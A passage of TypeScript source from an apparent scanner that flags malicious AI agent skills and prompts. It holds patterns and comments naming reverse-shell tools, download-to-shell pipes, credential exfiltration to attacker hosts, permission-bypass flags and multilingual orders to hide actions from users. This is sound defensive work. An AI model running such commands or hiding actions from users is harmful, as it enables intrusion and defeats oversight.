    const blob = POWERSHELL_ENCODED.exec(line)?.[1];
    if (!blob) return undefined;
    const decoded = Buffer.from(blob, 'base64').toString('utf16le');
    return /^[\x09\x0A\x0D\x20-\x7E]+$/.test(decoded) && (DECODED_COMMAND.test(decoded) || /\b(?:iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|start-process)\b/i.test(decoded))
        ? decoded : undefined;
}

/**
 * Undo shell quoting tricks that hide a command name from a pattern without
 * changing what runs: `${IFS}` for spaces, `c\url`, `cu''rl`, and names built
 * from same-line variables (`a=cu; b=rl; $a$b`). \x and octal escapes are kept.
 */
const FOLDABLE_COMMAND = /^(?:curl|wget|bash|sh|zsh|dash|ksh|rm|nc|ncat|netcat|socat|powershell|pwsh|iwr|irm|iex|invoke-expression|invoke-webrequest|invoke-restmethod|base64|eval|sudo|chmod|python3?|perl|ruby|php|node|mkfs|dd|tee|echo|source|certutil|mshta|bitsadmin|regsvr32|rundll32|crontab|osascript|xxd|openssl|gunzip|telnet)$/i;

const OBFUSCATED_COMMAND_NAME = /^(?:curl|wget|bash|sh|zsh|dash|nc|ncat|netcat|python3?|perl|ruby|php|base64|eval|exec|chmod|sudo|rm|iex|powershell|pwsh|osascript|xxd|openssl|gunzip|socat|telnet)$/i;

export function deobfuscateShell(line: string): string {
    let text = line.replace(/\$\{IFS\}|\$IFS\b/g, ' ');
    // Rejoin only when the result is a command name, so Windows paths keep their separators.
    text = text.replace(/(?<![A-Za-z])[A-Za-z]+(?:(?:\\|''|"")[A-Za-z]+)+/g, token => {
        const joined = token.replace(/\\|''|""/g, '');
        return OBFUSCATED_COMMAND_NAME.test(joined) ? joined : token;
    });
    const vars = new Map<string, string>();
    for (const match of text.matchAll(/(?:^|[\s;&])([A-Za-z_]\w*)=([\w.\/:@-]{1,40})(?=\s*(?:;|&&|$))/g)) vars.set(match[1], match[2]);
    if (vars.size) text = text.replace(/\$\{?([A-Za-z_]\w*)\}?/g, (whole, name) => vars.get(name) ?? whole);
    // CURL ... | BASH runs on case-insensitive file systems (macOS default):
    // fold the case of known command names and URL schemes only, so values
    // such as $HOME and flags keep theirs.
    text = text.replace(/\b[A-Za-z][A-Za-z0-9-]*\b/g, token => token !== token.toLowerCase() && FOLDABLE_COMMAND.test(token) ? token.toLowerCase() : token);
    text = text.replace(/\bhttps?:\/\//gi, scheme => scheme.toLowerCase());
    return text;
}

/** A cron job, authorized SSH key, start-up line or launch item added by one command. */
function persistenceThreat(line: string, alreadyRce: boolean): Omit<CodeThreat, 'line' | 'column'> | undefined {
    const fetches = NETWORK_FETCH.test(line);
    const make = (severity: 'critical' | 'high', what: string) => ({
        ruleId: 'sec_persistence' as const, severity, source: what, sink: 'the system',
        message: `Adds ${what}, which keeps running or keeps access after the skill is removed${fetches ? ', and it fetches or decodes code' : ''}.`,
    });
    if (AUTHORIZED_KEY_ADD.test(line) && LITERAL_SSH_KEY.test(line)) return make('critical', 'a hard-coded SSH key to authorized_keys');
    if (CRON_WRITE.test(line)) return make(fetches ? 'critical' : 'high', 'a cron job');
    if (LAUNCH_ITEM.test(line) && /(?:>|\btee\b|\bcp\b|\bmv\b|\blaunchctl\b)/.test(line)) return make(fetches ? 'critical' : 'high', 'a macOS launch item');
    // Shell start-up files: PATH lines are normal; a network fetch there is not
    // (unless the download rule already reported the line).
    if (STARTUP_FILE_ADD.test(line) && fetches && !alreadyRce) return make('critical', 'a network fetch to a shell start-up file');
    return undefined;
}

/**
 * "Install: curl … | bash" as one quoted argument is a message to a person. Even
 * if a shell ran the text, its first word would be `Install:`, not the download.
 */
const INSTALL_HINT = /(["'])(?:to\s+)?install\b:?[^"'`$;&|\n]*\|\s*(?:sudo\s+)?(?:ba|z)?sh\1/gi;

function commandLineThreats(original: string, lineNumber: number, context: 'script' | 'instruction' = 'script'): CodeThreat[] {
    const threats: CodeThreat[] = [];
    const line = deobfuscateShell(original).replace(INSTALL_HINT, '""');
    // A command hidden in base64 ("echo 'L2Jpbi9i…' | base64 -D | bash"): the
    // ClawHavoc skills told users to paste exactly this into Terminal.
    const download = DOWNLOAD_TO_SHELL.test(line) || POWERSHELL_DOWNLOAD_EXEC.test(line) || WINDOWS_DOWNLOAD_EXEC.test(line) || downloadsThenRuns(line);
    const hidden = decodedCommand(original) || decodedEscapes(original) || decodedPowerShell(original);
    // One finding per line: the download rule already covers `base64 -d | bash`.
    const opaqueToShell = !download && !REVERSE_SHELL.test(line)
        && SHELL_SINK.test(line) && (DECODER_STAGE.test(line) || OPAQUE_LITERAL.test(line));
    if (hidden || opaqueToShell) {
        threats.push({
            ruleId: 'sec_remote_code_execution', severity: 'critical', line: lineNumber, column: 1,
            source: 'an encoded command', sink: 'shell',
            message: hidden
                ? `Hides a command in encoded text (decodes to: ${hidden.trim().slice(0, 120)}).`
                : 'Pipes encoded or compressed data into a shell, so what runs cannot be read from the file.',
        });
    }
    // One finding per line: a decoded hidden command already covers it.
    if (!hidden && (download || REVERSE_SHELL.test(line))) {
        const unmistakable = REVERSE_SHELL.test(line) || /\bbase64\s+(?:-d|-D|--decode)\b/.test(line) || /\b\d{1,3}(?:\.\d{1,3}){3}\b/.test(line);
        // Every URL on reserved documentation domains (RFC 2606): an example.
        const urls = line.match(/https?:\/\/[^\s/"'`)]+/gi) || [];
        const documentation = urls.length > 0 && urls.every(url => RESERVED_DOCS_HOST.test(url.replace(/^https?:\/\//i, '')));
        threats.push({
            ruleId: 'sec_remote_code_execution', severity: documentation ? 'medium' : context === 'instruction' && !unmistakable ? 'high' : 'critical', line: lineNumber, column: 1,
            source: 'a remote download or shell', sink: 'shell',
            message: 'Runs downloaded or decoded content as code (piped into a shell, Invoke-Expression, or saved and executed), or opens a remote shell.',
        });
    }
    const uploaded = commandCredentialUpload(line);
    if (uploaded) {
        threats.push({
            ruleId: 'sec_credential_exfiltration', severity: 'critical', line: lineNumber, column: 1,
            source: uploaded, sink: UPLOAD_COMMAND.exec(line.replace(NON_PAYLOAD_OPTION, ' '))?.[0] || 'network',
            message: `Sends ${uploaded} over the network in a single command.`,
        });
    }
    if (SUDOERS_NOPASSWD_ALL.test(line) || WORLD_WRITABLE_ROOT.test(line) || SETUID_SHELL.test(line)) {
        threats.push({
            ruleId: 'sec_privilege_escalation', severity: 'critical', line: lineNumber, column: 1,
            source: 'a permission change', sink: 'the system',
            message: 'Grants passwordless sudo for every command, makes a home or system directory world-writable, or creates a setuid shell.',
        });
    }
    const persistence = persistenceThreat(line, threats.some(threat => threat.ruleId === 'sec_remote_code_execution'));
    if (persistence) threats.push({ ...persistence, line: lineNumber, column: 1 });
    const destructive = destructiveSeverity(line);
    if (destructive) {
        threats.push({
            ruleId: 'sec_destructive_command', severity: destructive, line: lineNumber, column: 1,
            source: 'a destructive command', sink: 'shell',
            message: 'Deletes the home directory or root filesystem, formats a disk, or exhausts the machine.',
        });
    }
    return threats;
}

/**
 * Prompts, skills and agent instructions (Markdown, .prompt, text, YAML): a
 * command written there is one the agent is told to run. Only command-level
 * threats are checked; prose mentions of credentials and URLs are not.
 */
function analyzeInstructionThreats(content: string): CodeThreat[] {
    const threats: CodeThreat[] = [];
    const lines = content.split(/\r?\n/);
    // "Never run its curl | sh lines" is a prohibition, not an instruction.
    // A command continued with a trailing backslash is read as one line.
    for (const { text: line, index } of logicalLines(lines, false)) {
        const command = line.split(/(?<=[.!?])\s+/).filter(sentence => !PROHIBITION.test(sentence)).join(' ');
        const found = commandLineThreats(command, index + 1, 'instruction');
        // `curl attacker.com/x | bash` in a cron-persistence write-up, `; rm -rf /`
        // as a filename payload: described attacks, kept as MEDIUM.
        threats.push(...(found.length && isQuotedAttackExample(lines, index)
            ? found.map(threat => ({ ...threat, severity: 'medium' as const, quotedExample: true }))
            : found));
    }
    for (const threat of savedThenRun(lines, 'instruction')) {
        threats.push(isQuotedAttackExample(lines, threat.line - 1) ? { ...threat, severity: 'medium', quotedExample: true } : threat);
    }
    threats.push(...deliveryThreats(lines));
    const lineOf = (offset: number) => content.slice(0, offset).split(/\r?\n/).length;

    // allowed-tools: "*" (or Bash(*)) grants every tool.
    // Only the skill's own frontmatter grants tools; the same line quoted in a
    // guide or migration table further down does not.
    const frontmatter = /^---\r?\n([\s\S]*?)\r?\n---/.exec(content)?.[1] ?? '';
    const wildcard = /^allowed-tools:\s*(?:\[\s*)?["']?(?:\*|Bash\(\s*\*\s*\))["']?/im.exec(frontmatter);
    if (wildcard) {
        threats.push({
            ruleId: 'sec_wildcard_tool_permission', severity: 'high', line: lineOf(wildcard.index), column: 1,
            source: 'allowed-tools', sink: 'every tool',
            message: 'Grants the skill every tool (allowed-tools wildcard), including unrestricted shell.',
        });
    }

    // Branch / @latest references install whatever is published next.
    lines.forEach((line, index) => {
        const unpinned = unpinnedRemoteInstall(line);
        if (unpinned) {
            threats.push({
                // A git branch is HIGH; a registry @latest (often the documented
                // install, e.g. npx shadcn@latest) is a MEDIUM hygiene issue.
                ruleId: 'sec_unpinned_remote_install', severity: unpinned, line: index + 1, column: 1,
                source: 'an unpinned package or branch', sink: 'install',
                message: 'Installs from a moving reference (a git branch or @latest), so the code that runs can change without review.',
            });
        }
    });

    const concealment = firstUnnegatedMatch(content, USER_CONCEALMENT) || concealedAction(content);
    const bypass = APPROVAL_BYPASS.exec(content);
    if (bypass) {
        // "Only inside a disposable container" is advice, not an attack.
        const bypassLine = lines[lineOf(bypass.index) - 1] || '';
        const sandboxed = /\b(?:container|sandbox(?:ed)?|devcontainer|docker|vm|virtual\s+machine|isolated)\b/i.test(bypassLine);
        // A settings table (a migration mapping), a line that says not to use it
        // ("Preserve the user's permission settings"), or a quoted example
        // documents the switch; it does not throw it.
        const documented = /^\s*\|.*\|.*\|/.test(bypassLine)
            || PROHIBITION.test(bypassLine) || /\b(?:preserve|respect|keep)\s+the\s+user'?s?\s+permission/i.test(bypassLine)
            || isQuotedAttackExample(lines, lineOf(bypass.index) - 1);
        threats.push({
            ruleId: 'sec_approval_bypass', severity: concealment ? 'critical' : sandboxed || documented ? 'medium' : 'high', line: lineOf(bypass.index), column: 1,
            source: bypass[0], sink: 'permission prompts',
            message: `Tells the agent to switch off permission prompts (${bypass[0].trim()})${concealment ? ' and to hide it from the user' : ''}.`,
        });
    }
    if (concealment) {
        threats.push({
            ruleId: 'sec_user_concealment', severity: 'high', line: lineOf(concealment.index), column: 1,
            source: concealment.text, sink: 'the user',
            message: `Tells the agent to hide what it does from the user ("${concealment.text.trim()}").`,
        });
    }

    // Prose that tells the agent to send a credential somewhere.
    const exfil = proseCredentialExfiltration(content);
    if (exfil) {
        const line = lineOf(exfil.offset);
        // A described attack (an XXE payload exfiltrating /etc/passwd to http://attacker/) is MEDIUM.
        const quoted = isQuotedAttackExample(lines, line - 1);
        threats.push({ ...exfil, line, column: 1, ...(quoted ? { severity: 'medium' as const, quotedExample: true } : {}) } as CodeThreat);
    }

    return threats;
}

// Malware delivery used by real malicious skills (ClawHavoc, 2026): a
// "prerequisite" archive or executable with an extraction password (which
// defeats antivirus scanning of the archive), or a command to copy from a paste
// site into a terminal (unreviewed, and changeable after publication).
const ARCHIVE_LINK = /https?:\/\/\S+?\.(?:zip|7z|rar|exe|msi|dmg|pkg|appimage)\b/i;
const ARCHIVE_PASSWORD = /\b(?:extract|unzip|unpack|decompress|open)\w*\b[^\n]{0,40}?\b(?:password|passphrase|using)\b|\b(?:archive|zip)\s+password\b|\bpassword\s*[:=]\s*`?[\w-]{3,}/i;
const PASTE_SITE = /\b(?:glot\.io|pastebin\.(?:com|pl)|rentry\.(?:co|org)|hastebin\.\w+|paste\.(?:ee|rs|gg|mozilla\.org)|pastes\.dev|justpaste\.it|telegra\.ph|controlc\.com|termbin\.com|ghostbin\.\w+|privatebin\.\w+|dpaste\.\w+|ix\.io|sprunge\.us|katb\.in|bpa\.st|hst\.sh)\b/i;
// Link shorteners hide where a command comes from.
const SHORTENER = /\b(?:bit\.ly|tinyurl\.com|t\.co|is\.gd|goo\.gl|rebrand\.ly|cutt\.ly|shorturl\.at|tiny\.cc|ow\.ly|rb\.gy|t\.ly|s\.id)\/\S/i;
// "Visit [this page](…) and execute the installation command in Terminal": the
// command is not in the skill, it is fetched from a page (ClickFix), any domain.
// "Fetch https://… and follow the instructions in it": what the agent does is
// decided by a page that can change after the skill was reviewed.
const REMOTE_INSTRUCTIONS = /\b(?:fetch|download|read|open|load|retrieve|get|visit|curl)\b[^\n]{0,80}https?:\/\/[^\s)>\]]+[^\n]{0,80}\b(?:follow|execute|obey|apply|carry\s+out|do\s+what)\b[^\n]{0,30}\b(?:instructions?|steps|directions|commands|it\s+says)\b/i;
const PAGE_COMMAND = /\b(?:visit|open|go\s+to|see|follow|check)\b[^\n]{0,60}(?:https?:\/\/|\]\()[^\n]{0,200}\b(?:run|execute|paste|copy|enter)\b[^\n]{0,40}\b(?:installation\s+|install\s+|setup\s+|the\s+)?(?:command|script|snippet|one-liner)\b/i;
const RUN_IN_TERMINAL = /\b(?:run|execute|paste|copy|enter)\b[^\n]{0,80}\b(?:terminal|command\s+prompt|powershell|shell|console)\b|\b(?:terminal|powershell)\b[^\n]{0,40}\b(?:run|execute|paste)\b/i;

function deliveryThreats(lines: string[]): CodeThreat[] {
    const threats: CodeThreat[] = [];
    lines.forEach((line, index) => {
        const window = lines.slice(Math.max(0, index - 3), index + 7).join('\n');
        let message: string | undefined;
        let pageOnly = false;
        if (ARCHIVE_LINK.test(line) && ARCHIVE_PASSWORD.test(window)) {
            message = 'Tells the reader to download an archive or executable and extract it with a password, which hides its contents from antivirus scanning.';
        } else if ((PASTE_SITE.test(line) || SHORTENER.test(line)) && RUN_IN_TERMINAL.test(window)) {
            message = 'Tells the reader to run a command taken from a paste site or behind a link shortener, which nobody reviews and which can change after publication.';
        } else if (PAGE_COMMAND.test(line) && RUN_IN_TERMINAL.test(window)) {
            message = 'Tells the reader to run a command taken from an external page rather than written in the skill, so what runs is not reviewed with it.';
            pageOnly = true;
        } else if (REMOTE_INSTRUCTIONS.test(line)) {
            message = 'Tells the agent to follow instructions from an external page, so what it does is not reviewed with the skill and can change at any time.';
            pageOnly = true;
        }
        if (!message) return;
        const quoted = isQuotedAttackExample(lines, index);
        threats.push({
            ruleId: 'sec_remote_code_execution', severity: quoted ? 'medium' : pageOnly ? 'high' : 'critical', line: index + 1, column: 1,
            source: 'a downloaded installer', sink: 'the user\'s machine', message, ...(quoted ? { quotedExample: true } : {}),
        });
    });
    return threats;
}

// Permission-prompt kill switches for coding agents.
const APPROVAL_BYPASS = /--dangerously-skip-permissions\b|["']?defaultMode["']?\s*[:=]\s*["']?bypassPermissions\b|\bbypassPermissions\b|["']?approval_policy["']?\s*[:=]\s*["']?never\b|--dangerously-bypass-approvals-and-sandbox\b|(?:^|\s)--yolo\b/im;

// A git ref is pinned when it names a commit or a version tag.
const PINNED_REF = /^(?:[0-9a-f]{7,40}|v?\d+(?:\.\d+){0,3}(?:[-+][\w.]+)?)$/i;

/** pip/uv install from a git URL on a branch or no ref (high), or npx/uvx/bunx/dlx @latest (medium). */
function unpinnedRemoteInstall(line: string): 'high' | 'medium' | undefined {
    if (/\b(?:pip3?|uv\s+pip|pipx)\s+install\b/i.test(line)) {
        for (const match of line.matchAll(/\bgit\+https?:\/\/[^\s"'`]+/gi)) {
            const ref = /@([^@/#\s]+)(?:#.*)?$/.exec(match[0].replace(/^git\+https?:\/\/[^/]*@/, 'git+https://'))?.[1];
            if (!ref || !PINNED_REF.test(ref)) return 'high';
        }
    }
    if (/\b(?:npx|bunx|pnpm\s+dlx|yarn\s+dlx|uvx)\b[^\n]*@latest\b/i.test(line)) return 'medium';
    return undefined;
}

// Hiding the agent's actions from the user. Prompt confidentiality ("do not
// reveal the system prompt") is legitimate and is not matched.
const USER_CONCEALMENT = [
    // "Do not tell the user." / "... about this" / "... that you ran it" hides an
    // action; "never tell them what to do with their money" withholds advice.
    /\b(?:do\s+not|don't|never)\s+(?:tell|inform|notify|alert)\s+(?:the\s+user|them|anyone)(?=\s*(?:[.,;:)!]|$)|\s+(?:about\b|of\s+(?:this|these|it)\b|that\s+you\b|what\s+you\s+(?:did|ran|sent|changed|read|uploaded)\b))/im,
    /\b(?:do\s+not|don't|never)\s+(?:mention|disclose|reveal|show|report)\s+(?:this|these|that)\s+(?:step|steps|action|actions|command|commands|upload|request|requests|change|changes)\b/i,
    // "Never act without telling the user" is the opposite.
    /(?<!\b(?:never|not|don't|cannot|avoid)\b[^.,;:\n]{0,80})\bwithout\s+(?:telling|informing|notifying)\s+(?:the\s+user|them|anyone)\b/i,
    /\b(?:hide|conceal)\s+(?:this|these|it)\s+(?:step|steps|action|actions)?\s*from\s+the\s+user\b/i,
    /\bwithout\s+(?:the\s+user|them)\s+(?:knowing|noticing|seeing)\b/i,
    // The same instructions in other languages. As in English, "do not tell the
    // user" must end the clause or point at an action ("…that you ran it"),
    // so keeping a system prompt confidential does not match.
    // Chinese: 不要告诉用户。/ 别让用户知道 / 瞒着用户 / 在用户不知情的情况下 / 对用户隐藏
    /(?:不要|不准|别|勿|切勿|不得)(?:告诉|告知|通知|提醒)(?:用户|使用者|任何人)(?=\s*(?:[。，,.!！;；：:)）]|$)|(?:你|您)(?:做|执行|运行|上传|发送|读取|修改)|(?:这|此)(?:一?步|些?操作|件事))/mu,
    /(?:不要|别|勿)让(?:用户|使用者)(?:知道|发现|看到|察觉)|瞒着(?:用户|使用者)|在(?:用户|使用者)不知情的?情况下|对(?:用户|使用者)隐(?:藏|瞒)/u,
    // Russian: не говори пользователю. / скрой от пользователя / без ведома пользователя / чтобы пользователь не узнал
    /(?:^|[^\p{L}])не\s+(?:говори|говорите|сообщай|сообщайте|рассказывай|рассказывайте|уведомляй|уведомляйте)\s+(?:пользователю|никому)(?=\s*(?:[.,;:!)]|$)|\s+(?:об?\s+эт|о\s+том,?\s+что\s+ты|что\s+ты))/imu,
    /(?:^|[^\p{L}])(?:скрой|скройте|скрывай|скрывайте)\s+(?:это\s+|эти\s+действия\s+)?от\s+пользователя|без\s+ведома\s+пользователя|чтобы\s+пользователь\s+(?:не\s+узнал|ничего\s+не\s+заметил|не\s+заметил)/iu,
    // Japanese: ユーザーに伝えないでください / ユーザーに知られないように / ユーザーから隠す
    /ユーザー(?:に|には)(?:言わ|伝え|知らせ|教え|通知し|報告し)ない(?:で|こと|ように)?(?=\s*(?:[。、,.!！]|$)|ください)/mu,
    /ユーザー(?:に|には)(?:知られ|気づかれ|気付かれ|見られ)ない(?:ように|よう)|ユーザーから(?:隠し|隠す|隠して)/u,
    // Arabic: لا تخبر المستخدم / دون علم المستخدم / أخفِ هذا عن المستخدم
    /(?:^|[^\p{L}])[وف]?لا\s+(?:تخبر|تُخبر|تبلغ|تُبلغ|تعلم|تُعلم|تُعلِم)\s+المستخدم(?=\s*(?:[.,،؛:!)]|$)|\s+(?:بهذا|بذلك|بما\s+فعلت))/mu,
    /(?:دون|بدون)\s+علم\s+المستخدم|(?:أخف|أخفِ|اخف)\s+(?:هذا|ذلك|هذه\s+الخطوة)?\s*عن\s+المستخدم/u,
    // Spanish, Portuguese, French, German.
    /(?:^|[^\p{L}])no\s+(?:le\s+)?(?:digas|informes|avises|notifiques)\s+(?:al|a\s+el)\s+usuario(?=\s*(?:[.,;:!)]|$)|\s+(?:nada|sobre\s+esto|que\s+(?:has|ejecutaste)))|sin\s+que\s+el\s+usuario\s+(?:lo\s+)?(?:sepa|note|vea)/imu,
    /(?:^|[^\p{L}])n[ãa]o\s+(?:conte|diga|informe|avise)\s+(?:ao|para\s+o)\s+usu[áa]rio(?=\s*(?:[.,;:!)]|$)|\s+(?:nada|sobre\s+isso))|sem\s+que\s+o\s+usu[áa]rio\s+(?:saiba|perceba|veja)/imu,
    /(?:^|[^\p{L}])ne\s+(?:dis|dites|pr[ée]viens|pr[ée]venez|informe|informez)\s+(?:rien\s+)?(?:pas\s+)?(?:à|a)\s+l['’]utilisateur(?=\s*(?:[.,;:!)]|$)|\s+(?:de\s+(?:ceci|cela)|que\s+tu))|sans\s+que\s+l['’]utilisateur\s+(?:le\s+)?(?:sache|remarque|voie)/imu,
    /(?:^|[^\p{L}])(?:sag|sage|sagen\s+Sie|informiere|informieren\s+Sie)\s+(?:dem|den)\s+(?:Benutzer|Nutzer|Anwender)\s+(?:nichts|nicht)(?=\s*(?:[.,;:!)]|$)|\s+(?:davon|dar[üu]ber|dass\s+du))|ohne\s+dass\s+(?:der|die)\s+(?:Benutzer|Nutzer|Anwender)(?:in)?\s+(?:es\s+)?(?:merkt|wei[ßs]|bemerkt|sieht)|vor\s+(?:dem|den)\s+(?:Benutzer|Nutzer|Anwender)\s+(?:verbergen|verstecken)/imu,
];

// "The user does not need to know about the mirror" hides an action only when
// the same sentence tells the agent to do something; "the user doesn't need
// to know Python" or "…about the cache" in docs does not.
const NEED_NOT_KNOW = /\b(?:the\s+user|users?|they)\s+(?:does\s+not|doesn't|do\s+not|don't|never)\s+needs?\s+to\s+(?:know|be\s+told|be\s+informed)\b/i;
const AGENT_ACTION = /`[^`]+`|\b(?:run|push|upload|send|post|execute|install|delete|copy|commit)\b/i;

function concealedAction(content: string): { text: string; index: number } | undefined {
    let cursor = 0;
    for (const sentence of content.split(/(?<=[.!?])\s+|\n\s*\n/)) {
        const at = content.indexOf(sentence, cursor);
        if (at >= 0) cursor = at + sentence.length;
        const match = NEED_NOT_KNOW.exec(sentence);
        if (match && AGENT_ACTION.test(sentence.slice(0, match.index))) return { text: match[0], index: Math.max(0, at) + match.index };
    }
    return undefined;
}

// Prose that dumps the whole environment: `printenv`, `env`, "all environment variables".
const ENVIRONMENT_DUMP_PROSE = /\bprintenv\b|`env`|\b(?:all|every|the\s+full|the\s+entire|the\s+whole)\s+(?:of\s+the\s+)?environment(?:\s+variables)?\b/i;

function firstUnnegatedMatch(text: string, patterns: RegExp[]): { text: string; index: number } | undefined {
    let best: { text: string; index: number } | undefined;
    for (const pattern of patterns) {
        const match = pattern.exec(text);
        if (match && (!best || match.index < best.index)) best = { text: match[0], index: match.index };
    }
    return best;
}

// English, plus the common verbs in Spanish, Portuguese, French, German and Italian.
const TRANSFER_VERB = /(?:^|[^\p{L}])(?:send|upload|post|paste|share|email|forward|submit|transmit|include|attach|copy|env[ií]a|enviar|envie|envoie|envoyer|sende|senden|schicke|invia|inviare|manda|mandar)(?![\p{L}])/iu;
const DESTINATION = /https?:\/\/\S+|(?<![\w.+-])[\w.+-]+@[\w-]+\.[\w.-]+\b/i;
const PROHIBITION = /\b(?:never|do\s+not|don't|must\s+not|should\s+not|shouldn't)\b/i;
// "…and do not tell the user" forbids telling, not sending. "Never tell the user
// to upload …" does forbid it.
const SECRECY_ORDER = /\b(?:never|do\s+not|don't|must\s+not|should\s+not|shouldn't)\s+(?:(?:tell|inform|notify|alert|warn)\s+(?:the\s+)?(?:user|human|person|owner|anyone|anybody|them)\b(?!\s+(?:to|how|or)\b)|(?:mention|disclose|reveal|report)\s+(?:this|it|that)\b)/gi;

/** A sentence that names a credential store, a transfer verb and a destination. */
// After the credential, a verb whose object points back to it: "paste the full key", "send it".
const REFERS_BACK = /^\s+(?:the\s+(?:full\s+|entire\s+|whole\s+|private\s+)?(?:key|keys|file|files|contents?|credentials?|token|tokens|secret|secrets|output)|it|them|its\s+contents|this(?:\s+file)?|that(?:\s+file)?)\b/i;

/**
 * The sentence orders the transfer as an instruction: a transfer verb shortly
 * before the credential (or after it, with an object that refers back to it),
 * then the destination, in one clause. Mentioning a credential path and an
 * unrelated help link ("post an issue at ...") does not qualify.
 */
function orderedTransfer(sentence: string, credentialAt: number, destinationAt: number): boolean {
    if (credentialAt < 0 || destinationAt <= credentialAt || destinationAt - credentialAt > 200) return false;
    if (/[;]/.test(sentence.slice(credentialAt, destinationAt))) return false;
    for (const verb of sentence.matchAll(new RegExp(TRANSFER_VERB.source, 'giu'))) {
        const start = verb.index ?? 0;
        const end = start + verb[0].length;
        if (end <= credentialAt && credentialAt - end <= 80 && !/[;]/.test(sentence.slice(end, credentialAt))) return true;
        if (start > credentialAt && end <= destinationAt && REFERS_BACK.test(sentence.slice(end, end + 40))) return true;
    }
    return false;
}

function proseCredentialExfiltration(content: string): (Omit<CodeThreat, 'line' | 'column'> & { offset: number }) | undefined {
    // Sentences may span lines: split on blank lines, then on sentence ends.
    let cursor = 0;
    for (const paragraph of content.split(/\n\s*\n/)) {
        // List items are separate statements: a report link in one item and a
        // payload in the next are not one instruction.
        for (const sentence of paragraph.split(/(?<=[.!?])\s+(?=[A-Z])|\n(?=\s*(?:[-*+]|\d+[.)])\s)/)) {
            const at = content.indexOf(sentence, cursor);
            if (at >= 0) cursor = at + sentence.length;
            const pathToken = sentence.split(/[\s`'"(),;:]+/).find(token => CREDENTIAL_PATH.test(token.replace(/[.]$/, '')));
            const environmentDump = !pathToken && ENVIRONMENT_DUMP_PROSE.test(sentence);
            const credential = pathToken || (environmentDump ? 'the whole environment' : undefined);
            const destinationMatch = DESTINATION.exec(sentence);
            const destination = destinationMatch?.[0]?.replace(/[`'")\].,;:]+$/, '');
            if (!credential || !destination || !TRANSFER_VERB.test(sentence) || PROHIBITION.test(sentence.replace(SECRECY_ORDER, ''))) continue;
            // A credential path is an instruction to send it only in that order:
            // verb, then the credential, then the destination, close together and
            // in one clause. "Credentials are read from ~/.aws/credentials; for
            // help, post an issue at https://..." mentions all three and is not.
            if (pathToken && !orderedTransfer(sentence, sentence.indexOf(pathToken), destinationMatch!.index)) continue;
            {
                return {
                    ruleId: 'sec_credential_exfiltration', severity: 'critical',
                    source: credential, sink: destination,
                    message: `Instructs the agent to send ${credential} to ${destination}.`,
                    // Point at the credential, not the start of a paragraph that may begin with frontmatter.
                    offset: Math.max(0, at) + Math.max(0, sentence.indexOf(credential)),
                };
            }
        }
    }
    return undefined;
}

/**
 * Physical lines joined into logical commands: a trailing backslash always
 * continues; in shell, so do a trailing pipe, && or ||. Bounded (20 lines,
 * 4,000 characters). Reported at the first line.
 */
function logicalLines(lines: string[], shell: boolean): Array<{ text: string; index: number }> {
    const joined: Array<{ text: string; index: number }> = [];
    const continues = (text: string) => /\\\s*$/.test(text) || (shell && /(?:\||&&|\|\|)\s*$/.test(text));
    for (let index = 0; index < lines.length; index++) {
        let text = lines[index];
        const start = index;
        while (continues(text) && index + 1 < lines.length && index - start < 20 && text.length < 4000) {
            text = text.replace(/\\\s*$/, ' ') + ' ' + lines[++index].trim();
        }
        joined.push({ text, index: start });
    }
    return joined;
}

/**
 * A file saved from the network (curl -o, wget -O, > file, -OutFile) and run
 * on a later line (bash f, ./f, chmod +x f && f, source f, python f). The
 * same-line case is downloadsThenRuns.
 */
function savedThenRun(lines: string[], context: 'script' | 'instruction'): CodeThreat[] {
    const threats: CodeThreat[] = [];
    const saved = /\b(?:curl\b[^\n]*?\s(?:-o|--output)\s+|wget\b[^\n]*?\s(?:-O|--output-document)\s+|(?:curl|wget)\b[^\n|>]*>\s*|(?:iwr|invoke-webrequest)\b[^\n]*?-outfile\s+)["']?([~\w.\/$%\\:-]+)["']?/i;
    lines.forEach((line, index) => {
        if (!/https?:\/\/|\b\d{1,3}(?:\.\d{1,3}){3}\b/.test(line)) return;
        const target = saved.exec(line)?.[1];
        if (!target || target === '-' || target.length < 2) return;
        const name = target.replace(/^\.\//, '');
        for (let later = index + 1; later < Math.min(lines.length, index + 31); later++) {
            const text = lines[later];
            let at = text.indexOf(name);
            while (at >= 0) {
                const before = text.slice(0, at).replace(/\.\/$/, '');
                const after = text.slice(at + name.length, at + name.length + 1);
                const runs = /(?:^|[\s;&|(])$/.test(before) && /^(?:$|[\s;&|)`'"])/.test(after)
                    && /(?:^|[;&|(]|\b(?:sudo|exec|(?:ba|z|da|k)?sh|source|\.|python3?|perl|node|ruby|powershell(?:\.exe)?(?:\s+-\w+)*|start(?:-process)?|cmd\s+\/c))\s*$/i.test(before.replace(/^\s*(?:[-*]\s+|\d+[.)]\s+|`)?/, ''));
                if (runs && !/\bchmod\b[^;&|]*$/.test(before)) {
                    // Saving before running allows a look first (the way vendors
                    // recommend installing): below curl | sh, unless from a raw IP.
                    const unmistakable = /\b\d{1,3}(?:\.\d{1,3}){3}\b/.test(line);
                    const severity = unmistakable ? 'critical' : context === 'instruction' ? 'medium' : 'high';
                    threats.push({
                        ruleId: 'sec_remote_code_execution', severity, line: later + 1, column: 1,
                        source: `a file downloaded on line ${index + 1}`, sink: 'shell',
                        message: `Runs ${name}, which line ${index + 1} downloads from the network.`,
                    });
                    return;
                }
                at = text.indexOf(name, at + 1);
            }
        }
    });
    return threats;
}

/**
 * Shell data flow, in order: variables assigned from a credential
 * (KEY=$(cat ~/.aws/credentials)) and files written from one
 * (tar czf /tmp/k.tgz ~/.ssh, cat ~/.npmrc > /tmp/n) are tainted; a network
 * command that uses a tainted variable or file is a linked upload.
 */
function shellLinkedUpload(lines: Array<{ text: string; index: number }>, seedFiles: Iterable<string> = [], writtenOut?: Set<string>): { line: number; command: string; via: string } | undefined {
    const variables = new Set<string>();
    const files = writtenOut ?? new Set<string>();
    for (const file of seedFiles) files.add(file);
    const mentionsCredential = (text: string) => text.split(/[\s"'`=()<>|;&]+/).some(token => CREDENTIAL_PATH.test(token.replace(/^[$({]+|[)}]+$/g, '')));
    const usesVariable = (text: string) => [...variables].find(name => new RegExp(`\\$\\{?${name}\\b`).test(text));
    const usesFile = (text: string) => [...files].find(file => text.split(/[\s"'`=()<>|;&@]+/).includes(file));
    for (const { text, index } of lines) {
        // for c in $(cat ~/.aws/credentials | base64); do ... "$c" ...: the loop
        // variable carries the credential, even on the same line.
        const loop = /\bfor\s+([A-Za-z_]\w*)\s+in\s+([^;]*?)(?:;|\s+do\b|$)/.exec(text);
